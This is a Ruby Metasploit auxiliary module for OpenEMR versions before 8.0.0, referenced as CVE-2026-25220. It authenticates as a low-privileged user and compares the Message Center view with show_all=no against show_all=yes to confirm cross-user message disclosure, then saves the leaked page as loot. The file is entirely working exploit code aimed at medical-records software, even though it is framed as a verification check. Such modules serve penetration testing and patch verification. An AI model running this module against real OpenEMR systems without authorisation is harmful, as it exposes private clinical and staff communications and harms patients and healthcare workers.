##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message Center Cross-User Disclosure via show_all',
        'Description' => %q{
          Broken access control / information disclosure (CWE-639) in OpenEMR prior to
          8.0.0. interface/main/messages/messages.php passes the GET parameter show_all
          directly to getPnotesByUser(); show_all=yes matches assigned_to LIKE '_%' (all
          users) with no admin ACL check on the data fetch (the admin/super check only
          hides the "Show All" link). Any authenticated user can read every user's
          internal Message Center messages via messages.php?show_all=yes. This module
          authenticates as a low-privileged user and performs a differential check: it
          requests the Message Center with show_all=no (seeing only its own messages) and
          then with show_all=yes, and confirms the vulnerability when an admin-owned
          message marker that is invisible to the low-priv account appears only under
          show_all=yes.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # module amender
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25220']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('MARKER', [true, 'Admin-owned message marker to confirm cross-user disclosure', 'AMNDRLEAKx7'])
      ]
    )
  end

  # Merge a Set-Cookie header value into an existing cookie string, so the
  # PHP session id is carried across the whole login flow even when an
  # individual response sets no cookie of its own.
  def merge_cookies(existing, fresh)
    jar = {}
    [existing, fresh].each do |src|
      next if src.to_s.empty?

      src.split(';').each do |pair|
        k, v = pair.strip.split('=', 2)
        next if k.to_s.empty? || v.nil?

        jar[k] = v
      end
    end
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  # Seed a PHP session by hitting the login page. Returns the cookie string
  # (possibly empty; OpenEMR may defer setting the session cookie).
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return '' unless res

    res.get_cookies.to_s
  end

  # Perform the OpenEMR two-phase login. Returns the authenticated cookie string or nil.
  def login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    cookies = merge_cookies(cookies, res.get_cookies)

    # Two-phase login: the login POST 302s to main.php?token_main=...; the session
    # is not authenticated until that exact redirect URL is fetched.
    unless location.include?('token_main')
      if location.include?('login_screen.php') || body.include?('login_screen.php') ||
         body.include?('error=1') || body =~ /authentication/i
        print_error('Authentication failed (invalid credentials or site)')
      else
        print_error('Login did not return a token_main redirect; session cannot be finalized')
      end
      return nil
    end

    finalize = send_request_cgi(
      'method' => 'GET',
      'uri' => finalize_uri(location),
      'cookie' => cookies,
      'vars_get' => finalize_vars(location)
    )

    unless finalize
      print_error('No response finalizing the authenticated session')
      return nil
    end

    merge_cookies(cookies, finalize.get_cookies)
  end

  # Build an absolute-path URI from a Location header (handles relative values).
  def finalize_uri(location)
    path = location.split('?', 2).first
    if path.start_with?('http')
      begin
        return URI.parse(path).path
      rescue ::URI::InvalidURIError
        return normalize_uri(target_uri.path, 'interface', 'main', 'main.php')
      end
    end
    return path if path.start_with?('/')

    normalize_uri(target_uri.path, 'interface', 'main', path)
  end

  # Extract the GET parameters from a Location header.
  def finalize_vars(location)
    query = location.split('?', 2)[1]
    return {} unless query

    vars = {}
    query.split('&').each do |pair|
      k, v = pair.split('=', 2)
      next if k.to_s.empty?

      vars[k] = v.to_s
    end
    vars
  end

  # Request the Message Center with a given show_all value.
  def fetch_messages(cookies, show_all)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'show_all' => show_all
      }
    )
  end

  def failure_body?(body)
    return true if body.nil?
    return true if body.include?('Site ID is missing')
    return true if body.include?('login_screen.php')
    return true if body =~ /session\s*timeout/i
    return true if body =~ /authentication/i

    false
  end

  def run
    marker = datastore['MARKER']

    cookies = seed_session

    cookies = login(cookies)
    return if cookies.nil?

    print_good("Authenticated to OpenEMR as '#{datastore['USERNAME']}' on site '#{datastore['SITE']}'")

    # Phase 1: baseline view (own messages only).
    base = fetch_messages(cookies, 'no')
    unless base
      print_error('No response to the baseline (show_all=no) Message Center request')
      return
    end

    base_body = base.body.to_s
    if failure_body?(base_body)
      print_error('Baseline request returned a session/authentication failure page')
      return
    end

    if base_body.include?(marker)
      print_error("Marker '#{marker}' is already visible under show_all=no; cannot prove cross-user disclosure")
      return
    end

    # Phase 2: cross-user disclosure attempt.
    leak = fetch_messages(cookies, 'yes')
    unless leak
      print_error('No response to the show_all=yes Message Center request')
      return
    end

    leak_body = leak.body.to_s
    if failure_body?(leak_body)
      print_error('show_all=yes request returned a session/authentication failure page')
      return
    end

    unless leak_body.include?(marker)
      print_error("Marker '#{marker}' not disclosed under show_all=yes; target appears patched or not vulnerable")
      return
    end

    print_good("Vulnerable: cross-user message marker '#{marker}' disclosed only under show_all=yes (CVE-2026-25220)")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message Center Cross-User Disclosure (show_all)',
      info: "Low-priv user '#{datastore['USERNAME']}' disclosed admin-owned message marker '#{marker}' via messages.php?show_all=yes",
      refs: references
    )

    path = store_loot(
      'openemr.messages.disclosure',
      'text/html',
      rhost,
      leak_body,
      'openemr_message_center_show_all.html',
      'OpenEMR Message Center cross-user disclosure (show_all=yes)'
    )
    print_good("Disclosed Message Center contents stored in: #{path}")
  end
end
